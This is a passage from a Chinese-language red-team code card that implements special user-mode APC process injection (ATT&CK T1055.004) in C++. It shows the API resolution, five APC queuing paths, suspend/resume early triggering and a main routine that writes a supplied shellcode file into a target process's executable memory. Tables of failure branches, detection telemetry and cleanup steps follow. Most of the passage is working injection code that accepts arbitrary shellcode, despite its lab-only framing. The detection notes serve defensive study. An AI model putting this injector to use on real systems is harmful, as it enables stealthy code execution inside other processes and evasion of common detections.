        emitLog(2, "WARN", "flush.ok", 0, "FlushInstructionCache failed", winErr(e).c_str());
    }
    // APC 例程入口即远程基址；RCX/dwData 在 direct 布局传基址本身，stub 布局传计数标记地址。
    s.regionOffsetArg = (o.layout == "stub") ? 0x10 : 0;
}
```
条件：见卡头前提；本段另需目标非 ACG/动态代码策略限制进程；`--layout stub` 仅在目标私有页写入自增标记，不执行外来代码。
检测/噪声：`VirtualAllocEx` + `WriteProcessMemory` + `VirtualProtectEx(PAGE_EXECUTE_READ)` 在目标内形成 `MEM_PRIVATE/MEM_COMMIT` 可执行页，是内存扫描与 EDR 私有可执行页遥测的目标；Sysmon 8（远线程）与 7（映像加载）不命中。

### 8. 入队 API 导出解析与五条入队路径

本段实现 `buildNumber`（`RtlGetVersion` 读取构建号）、`resolveApis`（解析 `ntdll` 与 `kernel32` 的相关导出）与 `queueSpecialApc`，按 `--queue-api` 分派 `QueueUserAPC`、`NtQueueApcThread`、`NtQueueApcThreadEx(flags=0)`、`NtQueueApcThreadEx(flags=1，特殊用户 APC)` 与 `QueueUserAPC2` 五条路径，并把返回码映射为 D02 退出码。

```cpp
// 特殊用户APC注入.cpp 第 8/10 段：入队 API 导出解析与五条入队路径
// 函数指针类型：Nt* 来自 ntdll（未链接 import lib），QueueUserAPC2 为较新 Win11 的可选导出。
using PFN_NT_QUEUE_APC_THREAD = NTSTATUS (NTAPI*)(HANDLE, PVOID, PVOID, PVOID, PVOID);
using PFN_NT_QUEUE_APC_THREAD_EX = NTSTATUS (NTAPI*)(HANDLE, ULONG_PTR, PVOID, PVOID, PVOID, PVOID);
using PFN_QUEUE_USER_APC2 = DWORD (WINAPI*)(PVOID, HANDLE, ULONG_PTR, ULONG_PTR);
using PFN_RTL_GET_VERSION = NTSTATUS (NTAPI*)(PRTL_OSVERSIONINFOW);
// buildNumber：读取系统构建号用于版本门禁；RtlGetVersion 不可用返回 0，调用方拒绝版本相关路径。
DWORD buildNumber() {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    auto fn = ntdll ? reinterpret_cast<PFN_RTL_GET_VERSION>(
        GetProcAddress(ntdll, "RtlGetVersion")) : nullptr;
    if (!fn) return 0;
    RTL_OSVERSIONINFOW vi{}; vi.dwOSVersionInfoSize = sizeof(vi);
    if (fn(&vi) != 0) return 0;
    return vi.dwBuildNumber;
}
// mapWin32QueueError：把 QueueUserAPC/QueueUserAPC2 返回 0 时的 GetLastError 映射为 D02 退出码与短码。
CardError mapWin32QueueError(DWORD e) {
    if (e == ERROR_ACCESS_DENIED) return CardError(4, "E_PERM", "QueueUserAPC denied: " + winErr(e));
    if (e == ERROR_INVALID_HANDLE) return CardError(1, "E_NOT_FOUND", "thread handle invalid: " + winErr(e));
    return CardError(2, "E_INTERNAL", "APC queue failed: " + winErr(e));
}
// mapNtQueueError：把 NtQueueApcThread/Ex 的负 NTSTATUS 映射为 D02 退出码与短码。
CardError mapNtQueueError(NTSTATUS st) {
    std::string d = "NtQueueApcThread failed: " + ntErr(st);
    if (st == kStatusAccessDenied) return CardError(4, "E_PERM", d);
    if (st == kStatusInvalidHandle) return CardError(1, "E_NOT_FOUND", d);
    if (st == kStatusInvalidParameter) return CardError(1, "E_ARG", d);
    if (st == kStatusNotSupported) return CardError(3, "E_VERSION", d);
    return CardError(2, "E_INTERNAL", d);
}
// queueSpecialApc：按 --queue-api 分派五条入队路径；入队成功仅代表 APC 已进入目标线程队列。
// 失败分支：导出/构建不满足抛 E_VERSION(3)，调用失败按 map*Error 抛出并记 apc.queue_fail。
void queueSpecialApc(const Options& o, TargetSession& s) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    HMODULE k32 = GetModuleHandleW(L"kernel32.dll");
    if (!ntdll || !k32) throw CardError(3, "E_VERIFY", "ntdll/kernel32 unavailable");
    PVOID routine = reinterpret_cast<PVOID>(
        reinterpret_cast<ULONG_PTR>(s.remoteBase));   // x64 下 APC 例程入口即远程页基址
    ULONG_PTR arg = reinterpret_cast<ULONG_PTR>(s.remoteBase) + s.regionOffsetArg;
    DWORD build = buildNumber();
    emitLog(0, "DEBUG", "api.resolved", 0,
            "resolved APC entry: api=" + o.queueApi + " build=" + std::to_string(build));
    if (o.queueApi == "qua") {
        // QueueUserAPC：PAPCFUNC 为 VOID CALLBACK(ULONG_PTR)，x64 下 RCX = dwData。
        if (!QueueUserAPC(reinterpret_cast<PAPCFUNC>(routine), s.thread, arg)) {
            CardError err = mapWin32QueueError(GetLastError());
            emitLog(3, "ERROR", "apc.queue_fail", err.code, "QueueUserAPC failed", err.detail.c_str());
            throw err;
        }
    } else {
        // NtQueueApcThread：PKNORMAL_ROUTINE(NormalContext, SystemArg1, SystemArg2) → RCX/RDX/R8。
        auto pNtQ = reinterpret_cast<PFN_NT_QUEUE_APC_THREAD>(
            GetProcAddress(ntdll, "NtQueueApcThread"));
        if (!pNtQ) throw CardError(3, "E_VERSION", "NtQueueApcThread export missing");
        if (o.queueApi == "ntq") {
            NTSTATUS st = pNtQ(s.thread, routine, reinterpret_cast<PVOID>(arg), nullptr, nullptr);
            if (st < 0) {
                CardError err = mapNtQueueError(st);
                emitLog(3, "ERROR", "apc.queue_fail", err.code, "NtQueueApcThread failed", err.detail.c_str());
                throw err;
            }
        } else {
            // NtQueueApcThreadEx 自 Win10 1709(build 16299) 提供；第二参数 flags=1 为特殊用户 APC。
            // 该参数在不同公开资料中记作 ApcReserveHandle / USER_APC_OPTION；本卡按库内归档原子测试取值 0/1。
            if (build < kBuildWin10Rs3) throw CardError(3, "E_VERSION", "NtQueueApcThreadEx requires Win10 1709+");
            auto pNtQEx = reinterpret_cast<PFN_NT_QUEUE_APC_THREAD_EX>(
                GetProcAddress(ntdll, "NtQueueApcThreadEx"));
            if (!pNtQEx) throw CardError(3, "E_VERSION", "NtQueueApcThreadEx export missing");
            if (o.queueApi == "ntqx" || o.queueApi == "ntqx-special") {
                ULONG_PTR flags = (o.queueApi == "ntqx-special") ? kApcFlagsSpecialUserApc : kApcFlagsNone;
                NTSTATUS st = pNtQEx(s.thread, flags, routine,
                                     reinterpret_cast<PVOID>(arg), nullptr, nullptr);
                if (st < 0) {
                    CardError err = mapNtQueueError(st);
                    emitLog(3, "ERROR", "apc.queue_fail", err.code, "NtQueueApcThreadEx failed", err.detail.c_str());
                    throw err;
                }
            } else {
                // 较新 Win11 的 QueueUserAPC2：special user-mode APC，增加第二数据参数（RCX/RDX）。
                // 签名与最低构建以目标 Windows SDK 的 processthreadsapi.h 为准；本卡按 build≥22000 门禁。
                if (build < kBuildWin11) throw CardError(3, "E_VERSION", "QueueUserAPC2 requires newer Win11");
                auto pQ2 = reinterpret_cast<PFN_QUEUE_USER_APC2>(
                    GetProcAddress(k32, "QueueUserAPC2"));
                if (!pQ2) throw CardError(3, "E_VERSION", "QueueUserAPC2 export missing");
                if (!pQ2(routine, s.thread, arg, 0)) {
                    CardError err = mapWin32QueueError(GetLastError());
                    emitLog(3, "ERROR", "apc.queue_fail", err.code, "QueueUserAPC2 failed", err.detail.c_str());
                    throw err;
                }
            }
        }
    }
    emitLog(1, "INFO", "apc.queued", 0,
            "user APC queued: api=" + o.queueApi +
            (o.queueApi == "ntqx-special" ? " flags=1(special)" : " flags=0"));
}
```
条件：见卡头前提；`ntqx`/`ntqx-special` 需 Win10 1709+，`qua2` 需较新 Win11 且导出存在；`QueueUserAPC2` 的具体声明以目标 SDK 核对，本卡未实机验证。
检测/噪声：`NtQueueApcThreadEx` 与 `QueueUserAPC2` 的跨进程调用是 EDR/ETW-TI 的 APC 队列遥测点；Sysmon 10 记录句柄访问，Sysmon 8 不覆盖 APC 入队。

### 9. 提前触发与等待判读

本段实现 `ResumeGuard`（任何失败分支都恢复被挂起的目标线程，保证挂起计数守恒）与 `triggerAndObserve`：按 `SuspendThread → queueSpecialApc → ResumeThread` 完成可选提前触发，再按 `--wait-ms` 等待目标线程对象，并用 `--layout stub` 的远程计数标记回读给出「已投递 / 未观测到投递」判读。

```cpp
// 特殊用户APC注入.cpp 第 9/10 段：提前触发与等待判读
// ResumeGuard：挂起目标线程后若入队抛错，析构自动 ResumeThread 回滚，避免目标线程永久挂起。
struct ResumeGuard {
    TargetSession& s;
    bool active = false;
    explicit ResumeGuard(TargetSession& session) : s(session) {}
    ~ResumeGuard() {
        if (!active) return;
        DWORD prev = ResumeThread(s.thread);
        s.suspended = false;
        if (prev == 0xFFFFFFFF) emitLog(3, "ERROR", "thread.resumed", 2,
                                        "ResumeThread rollback failed", winErr(GetLastError()).c_str());
        else emitLog(2, "WARN", "thread.resumed", 0, "thread resumed on rollback path");
    }
};
// triggerAndObserve：先可选挂起并排队 APC，再恢复线程并按 --wait-ms 观察结果；
// 挂起/恢复不替代可告警等待，恢复后目标仍须进入可告警等待才会投递用户态 APC。
void triggerAndObserve(const Options& o, TargetSession& s) {
    ResumeGuard resumeGuard(s);
    if (o.earlyTrigger) {
        DWORD prev = SuspendThread(s.thread);
        if (prev == 0xFFFFFFFF) {
            DWORD e = GetLastError();
            throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                            e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                            "SuspendThread failed: " + winErr(e));
        }
        s.suspendCount = prev; s.suspended = true; resumeGuard.active = true;
        emitLog(1, "INFO", "thread.suspended", 0,
                "target thread suspended for early queue: prev_count=" + std::to_string(prev));
    }
    // 关键顺序：SuspendThread → 入队 → ResumeThread；对已运行线程仍要求恢复后可告警。
    queueSpecialApc(o, s);
    if (resumeGuard.active) {
        DWORD prev = ResumeThread(s.thread);
        resumeGuard.active = false; s.suspended = false;
        if (prev == 0xFFFFFFFF) throw CardError(2, "E_INTERNAL",
                                                "ResumeThread failed: " + winErr(GetLastError()));
        emitLog(1, "INFO", "thread.resumed", 0,
                "target thread resumed: prev_count=" + std::to_string(prev));
    }
    if (o.waitMs == 0) return;  // 不等待线程对象时无法判断后续是否投递，日志止于 apc.queued
    // SYNCHRONIZE 句柄已按 --wait-ms 请求；等待的是线程对象是否终止，不是 APC 执行完成。
    DWORD wr = WaitForSingleObject(s.thread, o.waitMs);
    if (wr == WAIT_OBJECT_0) {
        emitLog(2, "WARN", "thread.exited", 0,
                "target thread exited; undelivered APCs are discarded");
    } else if (wr == WAIT_TIMEOUT) {
        emitLog(2, "WARN", "apc.wait_timeout", 0,
                "thread wait timed out; alertable state not confirmed");
    } else {
        throw CardError(2, "E_INTERNAL", "WaitForSingleObject failed: " + winErr(GetLastError()));
    }
    if (o.layout != "stub") return;
    // stub 布局在远程页偏移 0x10 放置 8 字节计数标记；APC 例程执行后将其加 1。
    ULONGLONG marker = 0; SIZE_T got = 0;
    PVOID markerAddr = reinterpret_cast<BYTE*>(s.remoteBase) + 0x10;
    if (ReadProcessMemory(s.proc, markerAddr, &marker, sizeof(marker), &got) &&
        got == sizeof(marker) && marker >= 1)
        emitLog(1, "INFO", "apc.delivered", 0, "stub marker observed: delivery confirmed",
                nullptr, static_cast<long long>(got));
    else
        emitLog(2, "WARN", "apc.pending", 0,
                "stub marker not observed: no alertable delivery confirmed");
}
```
条件：见卡头前提；`--early-trigger` 另需 `THREAD_SUSPEND_RESUME`，`--wait-ms > 0` 另需 `SYNCHRONIZE`；标记回读只在 `--layout stub` 与 `--wait-ms > 0` 同时进行。
检测/噪声：`SuspendThread`/`ResumeThread` 产生 EDR 线程挂起与恢复遥测；等待超时后 `apc.pending` 仅表示观察窗口内未确认投递，不能据此断定系统遥测中无 APC 入队。

### 10. 清理守卫、主流程 run 与 main

本段给出 `printHelp`、主流程 `run`（配置 → 自检/帮助 → 读桩 → 打开句柄 → 写远程页 → 触发入队 → 有意保留远程页并记 `apc.ok`）与 `wmain`（转换宽字符参数、按 D02 退出码统一写 `fatal` 日志）。异常路径依赖 `TargetSession` 与 `ResumeGuard` 析构完成回滚。

```cpp
// 特殊用户APC注入.cpp 第 10/10 段：清理守卫、主流程 run 与 main
// printHelp：输出本卡选项与隔离靶场边界；不读取配置、不打开进程，返回 void。
void printHelp() {
    std::printf("特殊用户 APC 注入 (R-C2X-149) — 仅隔离靶场自建可告警靶进程\n"
                "  --config <file>       JSON 配置入口（<CONFIG_FILE>）\n"
                "  --pid <n> --tid <n>   目标 PID/TID（<TARGET_PID>/<TARGET_TID>）\n"
                "  --shellcode <file>    自备无害测试桩（<SHELLCODE_FILE>）\n"
                "  --log-level <level>   DEBUG|INFO|WARN|ERROR（<LOG_LEVEL>）\n"
                "  --queue-api <api>     qua|ntq|ntqx|ntqx-special|qua2（默认 qua）\n"
                "  --layout <kind>       direct|stub（默认 direct）\n"
                "  --protect <kind>      rx|rwx（默认 rx）\n"
                "  --early-trigger       SuspendThread → 入队 → ResumeThread\n"
                "  --wait-ms <n>         等待目标线程对象终止 0..600000（默认 0）\n"
                "  --selftest            只读配置与桩文件自检，不触碰目标\n"
                "  --help                打印本帮助\n");
}
// run：整卡业务入口；按 D02 顺序完成配置合并、只读自检、句柄与远程页准备、APC 入队与观察。
// 失败分支由 CardError 与 TargetSession/ResumeGuard 析构回滚；返回 D02 退出码 0–4。
int run(int argc, char** argv) {
    Options o = loadConfig(argc, argv);
    if (o.help) { printHelp(); return 0; }
    if (o.selftest) { runSelftest(o); return 0; }
    // 先读自备桩再打开目标，避免桩文件非法时对目标进程产生任何跨进程副作用。
    std::vector<BYTE> code = readShellcode(o.shellcodePath);
    TargetSession session;
    openTarget(o, session);
    prepareRemoteMemory(o, code, session);
    triggerAndObserve(o, session);
    // 入队成功后有意保留远程页：APC 异步投递，释放页会使目标线程取指崩溃；清理靠销毁靶进程/恢复快照。
    session.keep = true;
    emitLog(1, "INFO", "apc.ok", 0,
            "APC queue finished; remote page intentionally kept for async delivery");
    return 0;
}
}  // namespace
// wmain：程序入口；把 UTF-16 参数转为 UTF-8 后调用 run，统一捕获异常并按 D02 写 fatal 与退出码。
// CardError 原样透传 code 与 shortCode；标准/未知异常归 E_INTERNAL(2)，不输出未知异常内容。
int wmain(int argc, wchar_t** argv) {
    std::vector<std::string> args;
    args.reserve(static_cast<size_t>(argc));
    for (int i = 0; i < argc; ++i) args.push_back(utf8FromWide(argv[i]));
    std::vector<char*> cargs;
    cargs.reserve(args.size());
    for (auto& a : args) cargs.push_back(const_cast<char*>(a.c_str()));
    try { return run(static_cast<int>(cargs.size()), cargs.data()); }
    catch (const CardError& e) {
        emitLog(3, "ERROR", "fatal", e.code, "aborted",
                (std::string(e.shortCode) + ": " + e.detail).c_str());
        return e.code;
    } catch (const std::exception& e) {
        emitLog(3, "ERROR", "fatal", 2, "aborted: unexpected exception", e.what());
        return 2;
    } catch (...) {
        emitLog(3, "ERROR", "fatal", 2, "aborted: unknown exception");
        return 2;
    }
}
```
条件：见卡头前提；入队成功后 `session.keep = true` 有意不释放远程页，须由销毁自建靶进程或恢复测试虚拟机快照完成最终回收。
检测/噪声：成功路径产生 `apc.queued` 与 `apc.ok`，目标侧存在私有可执行页；`main` 的 `fatal` 按 `CardError` 或 C++ 异常分类输出 rc=0–4，不写桩字节、绝对地址或凭据。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不读取配置、不打开目标 | 0 | `E_OK` |
| `--selftest` | 四层配置合并、桩文件读取与日志格式自检，`stdout` 输出 `selftest ok: ... no_target_touch=1`；不调用任何跨进程 API | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| 正常入队（`--queue-api qua` / `ntq` / `ntqx` / `ntqx-special` / `qua2`） | 打开进程与线程 → 写入并回读校验远程页 → 入队 → 保留远程页；`--layout stub --wait-ms > 0` 时若目标线程进入可告警等待，可回读到计数标记为 1 | 0 | `E_OK`（`apc.queued`/`apc.delivered`/`apc.ok`）；若未观测到标记则记 `apc.pending` 但仍退出 0 |
| `--early-trigger` | `SuspendThread → 入队 → ResumeThread`；入队抛错时 `ResumeGuard` 自动恢复挂起计数 | 0 或入队错误码 | `E_OK` / `E_PERM` 等（`thread.suspended`/`thread.resumed`） |
| 目标线程无可告警等待 | Win32/NT 入队调用均成功，`stderr` 停在 `apc.queued`（及可选的 `apc.wait_timeout`/`apc.pending`）；APC 挂起直到下一次告警，目标无私有页取指 | 0 | `E_OK`（`apc.wait_timeout`/`apc.pending`） |
| 目标线程在投递前退出 | 队列中的 APC 被丢弃；`--wait-ms` 命中 `WAIT_OBJECT_0` 记 `thread.exited`，`stub` 标记回读为 0 记 `apc.pending` | 0 | `E_OK`（`thread.exited`/`apc.pending`） |
| `QueueUserAPC`/`QueueUserAPC2` 返回 0 | 按 `GetLastError()` 分类：`5`→4、`6`→1、`31`→2、其余→2；入队前失败由 `TargetSession` 释放远程页 | 1/2/4 | `E_NOT_FOUND` / `E_INTERNAL` / `E_PERM`（`apc.queue_fail`） |
| `NtQueueApcThread`/`Ex` 返回负 `NTSTATUS` | `0xC0000022`→4、`0xC0000008`→1、`0xC000000D`→1、`0xC00000BB`→3、其余→2 | 1/2/3/4 | `E_PERM` / `E_NOT_FOUND` / `E_ARG` / `E_VERSION` / `E_INTERNAL` |
| `ntqx`/`ntqx-special` 构建低于 16299，`qua2` 低于 22000 或导出不存在 | 不调用未满足版本的 API，拒绝执行 | 3 | `E_VERSION`（`fatal`） |
| 目标为 PID 0/4、当前进程/线程、系统关键进程，或跨架构（WOW64/32 位） | 在 `OpenProcess`/`OpenThread` 前后护栏拒绝，不写远程内存 | 1 或 3 | `E_ARG` / `E_VERIFY`（`fatal`） |
| `ERROR_ACCESS_DENIED` 出现在打开进程/线程、分配、写入、改保护或入队 | 按权限错误退出，失败前已分配的远程页由析构释放 | 4 | `E_PERM`（`guard.critical`/`fatal`） |
| 远程回读校验不符 | 中止，不排队 APC，释放远程页 | 3 | `E_VERIFY`（`fatal`/`cleanup.freed`） |
| 显式 `--config` 不存在或不可读；JSON 语法/BOM/非 UTF-8/重复键/顶层非对象/超 1 MiB | 按 D02 第 3.2 节拒绝，不进入目标操作 | 1/3/4 | `E_ARG` / `E_JSON` / `E_PERM` |
| 字段类型不符（数字字段给字符串等）；参数越界或枚举非法 | 类型不符归 3，越界/枚举非法归 1 | 1 或 3 | `E_ARG` / `E_VERIFY` |

## 对应检测观测

以下观测点按 [T1055 进程注入子技术对照](../../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 第 4 节、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md) 与库内 [QueueUserAPC 文档](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/MicrosoftDocs-sdk-api/sdk-api-src/content/processthreadsapi/nf-processthreadsapi-queueuserapc.md)、[Asynchronous Procedure Calls](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/MicrosoftDocs-win32/desktop-src/Sync/asynchronous-procedure-calls.md) 整理；本卡只做文档核对，**未在实机采集事件**，字段名与规则名/阈值写卡时按目标 Windows 版本与检测平台回填。

- **Sysmon 10（`ProcessAccess`，跨进程句柄）**：注入方以 `0x1038` 打开 `<TARGET_PID>`、以 `0x0810`（或加 `0x2`/`0x00100000`）打开 `<TARGET_TID>`；`GrantedAccess` 中 `0x8`（`PROCESS_VM_OPERATION`）、`0x20`（`PROCESS_VM_WRITE`）、`0x10`（`PROCESS_VM_READ`）与 `0x10`（`THREAD_SET_CONTEXT`）组合是 T1055.004 的可用信号。Sysmon 10 粒度是句柄访问而非具体 API，普通读进程信息的工具也可能命中 `0x10`，需结合目标进程角色与时间窗降噪；对应规则名与阈值**写卡时回填**。
- **Sysmon 8 的覆盖缺口**：APC 注入不调用 `CreateRemoteThread`/`NtCreateThreadEx`，因此**不产生 Sysmon 8（CreateRemoteThread）**；同理不产生 Sysmon 7（Image loaded）。仅依赖「远程线程创建」规则的检测会漏报本技术，不能凭事件 8 缺失判定无注入。周边可见 Sysmon 1（`ProcessCreate`）与安全日志 4688 记录注入方命令行（含报告配置时）；对应规则名与阈值**写卡时回填**。
- **EDR / ETW-TI 的用户态 APC 队列遥测**：关注跨进程 `NtQueueApcThread`、`NtQueueApcThreadEx`（尤其第二参数 `QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC=1` 的特殊用户 APC）与较新版本的 `QueueUserAPC2` 调用栈，以及同调用链上的 `VirtualAllocEx`/`WriteProcessMemory`/`VirtualProtectEx`/`NtProtectVirtualMemory`。`Microsoft-Windows-Threat-Intelligence` 提供相关内核回调事件（字段名与可用事件随 Windows build 变化，消费通常需要 PPL/LightProtection 权限）；命中特征为「非系统组件对异进程分配私有可执行页后，对属于该进程的线程排入用户态 APC」。误报来源包括合法的异步 I/O 完成回调、定时器 APC 与同进程内 APC（如线程池），需结合调用方映像、页保护与跨进程标志区分。对应规则名与阈值**写卡时回填**。
- **目标线程执行位置与内存状态**：用户态 APC 由 `ntdll!KiUserApcDispatcher` 派发，线程在可告警等待返回 `WAIT_IO_COMPLETION`(`0x80`)；目标线程调用栈或采样 RIP 落在目标进程内 `MEM_PRIVATE` + `MEM_COMMIT` 且非任何已加载模块范围的可执行页，是进程注入的强线索。`--layout stub` 只在远程页改写 8 字节计数标记，便于靶场对照投递前后内存变化；真实防护应结合 `VirtualQuery` 页枚举、内存-磁盘映像对照与线程等待原因（`DelayExecution`/`UserRequest`）按时间戳对齐判断。对应规则名与阈值**写卡时回填**。
- **提前触发的附加信号**：`--early-trigger` 产生 `SuspendThread`/`ResumeThread`（`NtSuspendThread`/`NtResumeThread`）遥测与线程挂起计数变化，可与 APC 队列事件关联；Early Bird 变体另会产生 `CREATE_SUSPENDED` 子进程创建（Sysmon 1 + 10 + APC 队列），本卡不实现但规则可一并覆盖。对应规则名与阈值**写卡时回填**。
- **ATT&CK 回填**：`T1055.004`（Asynchronous Procedure Call，<https://attack.mitre.org/techniques/T1055/004/>），归属 `T1055`（Process Injection，<https://attack.mitre.org/techniques/T1055/>）；库内对照见 [T1055 进程注入子技术对照](../../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 第 4 节（Early Bird 与 `NtQueueApcThreadEx` 特殊用户 APC 原子测试）及 [注入变体](../../../../二进制/漏洞利用与开发/Shellcode命令卡/注入变体.md)。本卡专属检测规则映射条目与具体规则名**写卡时回填**。

## 清理与回滚

- 入队前的失败分支：`TargetSession` 析构自动调用 `VirtualFreeEx(proc, remoteBase, 0, MEM_RELEASE)` 释放已分配的远程私有页，并 `CloseHandle` 关闭进程与线程句柄，日志记 `cleanup.freed`；`--early-trigger` 期间入队失败由 `ResumeGuard` 析构调用 `ResumeThread` 恢复挂起计数，避免目标线程永久挂起。
- 入队成功后的保留与最终回收：APC 异步投递，程序有意不释放远程页（`session.keep = true`），日志记 `apc.ok`。隔离靶场的最终清理为**结束自建靶进程**（PowerShell `Stop-Process -Id <TARGET_PID> -Force`）或**恢复测试虚拟机快照**；不手工改写系统 DLL 或终止系统进程。复验可用进程与线程枚举确认 `<TARGET_PID>` 与 `<TARGET_TID>` 已消失，或重启靶进程后确认新建进程无残留私有可执行页。
- 删除测试产物：删除编译产生的 `特殊用户APC注入.exe`、`.obj`、重定向的 `stderr` 日志、临时 `cskf.json` 与自备桩文件；核对仓库中只保留本卡 Markdown，无二进制、日志或配置残留。
- 恢复环境设置：清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_TARGET_PID`、`CSKF_TARGET_TID`、`CSKF_SHELLCODE_FILE`、`CSKF_LOG_LEVEL`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_TARGET_PID CSKF_TARGET_TID CSKF_SHELLCODE_FILE CSKF_LOG_LEVEL`）；若为采集临时启用 Sysmon 配置、ETW 会话或 Analytic 通道，用备份配置恢复并停掉自建会话、删除采集到的 `.etl`/`.evtx` 副本；复验 `Get-ChildItem Env:CSKF_*` 为空且事件采集配置与测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../项目文档/数据契约.md)（卡头 7 字段、代码单元、构建/校验与收尾四节）、[写作规范](../../../../项目文档/写作规范.md)（写法与详尽注释要求）、[代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码与依赖基线）、[RED-C2X-HANDOFF.md](../../../../RED-C2X-HANDOFF.md)（R-C2X-149 需求行与交付约定）；本次按限制只写目标卡文件，未改清单与 README。
- [QueueUserAPC function](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/MicrosoftDocs-sdk-api/sdk-api-src/content/processthreadsapi/nf-processthreadsapi-queueuserapc.md)、[Asynchronous Procedure Calls](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/上游原文/MicrosoftDocs-win32/desktop-src/Sync/asynchronous-procedure-calls.md)：`THREAD_SET_CONTEXT`、FIFO 队列、`WAIT_IO_COMPLETION`、可告警等待入口、线程终止丢弃 APC 与跨进程排队限制（均为静态阅读，未实机验证）。
- [NtQueueApcThreadEx.go](../../../../检测响应/内存驻留与进程执行/AtomicRedTeam/atomics/T1055.004/src/x64/NtQueueApcThreadEx.go) 与 [T1055.004.yaml](../../../../检测响应/内存驻留与进程执行/AtomicRedTeam/atomics/T1055.004/T1055.004.yaml)：`QUEUE_USER_APC_FLAGS_NONE=0` / `QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC=1` 与第二参数 `1` 建立特殊用户 APC 的调用形态；[T1055.004 子技术对照](../../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 第 4 节、`T1055` 对照总表与 [QueueUserAPC 注入（R-C2X-17）](../../../../检测响应/免杀与终端规避/代码卡/注入/QueueUserAPC注入.md)、[注入变体](../../../../二进制/漏洞利用与开发/Shellcode命令卡/注入变体.md)：流程与检测观测方向。
- [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)：Sysmon 事件号与字段说明。

### 官方文档与上游出处（取得日期 2026-12-23；除注明外按库内归档核对）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| QueueUserAPC function (processthreadsapi.h) | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-queueuserapc> | 库内归档 `ms.date 12/05/2018`；备注指向 QueueUserAPC2 与 special user-mode APC | 文档 CC BY 4.0 |
| Asynchronous Procedure Calls | Microsoft（MicrosoftDocs/win32） | <https://learn.microsoft.com/en-us/windows/win32/sync/asynchronous-procedure-calls> | 库内归档 `ms.date 05/31/2018` | 文档 CC BY 4.0 |
| QueueUserAPC2 function (processthreadsapi.h) | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-queueuserapc2> | 较新 Win11 提供；库内未归档正文，最低构建与签名写卡时按目标 SDK 核对 | 文档 CC BY 4.0 |
| ntapi `NtQueueApcThreadEx` 与 Special User APC 原子测试 | Red Canary（Atomic Red Team，源码署名 Ne0nd0g/go-shellcode） | 库内归档 <https://github.com/redcanaryco/atomic-red-team> 对应 `T1055.004` | `T1055.004.yaml` 与 `src/x64/NtQueueApcThreadEx.go` 归档版本 | Apache-2.0（Atomic Red Team）；上游源码遵守各自许可 |
| Windows SDK / MSVC 工具集下载与版本说明 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（按 D02 第 8 节基线，实际以卡内 `cl` 输出为准） | 官方文档与工具许可见对应页面 |
| MITRE ATT&CK：T1055 Process Injection；T1055.004 Asynchronous Procedure Call | The MITRE Corporation | <https://attack.mitre.org/techniques/T1055/> ；<https://attack.mitre.org/techniques/T1055/004/> | 页面版本以官方站点为准 | CC BY-SA 4.0（编号与名称仅作出处标注） |

### 许可

本文与所附 C++17 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、API 名称、事件编号、常量、NTSTATUS、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；库内归档的 Atomic Red Team 源码仅作机制事实与参数取值出处，未复制其代码、不构成再授权。文中不包含真实 C2 地址、令牌、凭据、密钥与真实恶意代码；示例时间戳、PID/TID 与桩字节均为虚构或自备无害内容。
取得日期：2026-12-23。
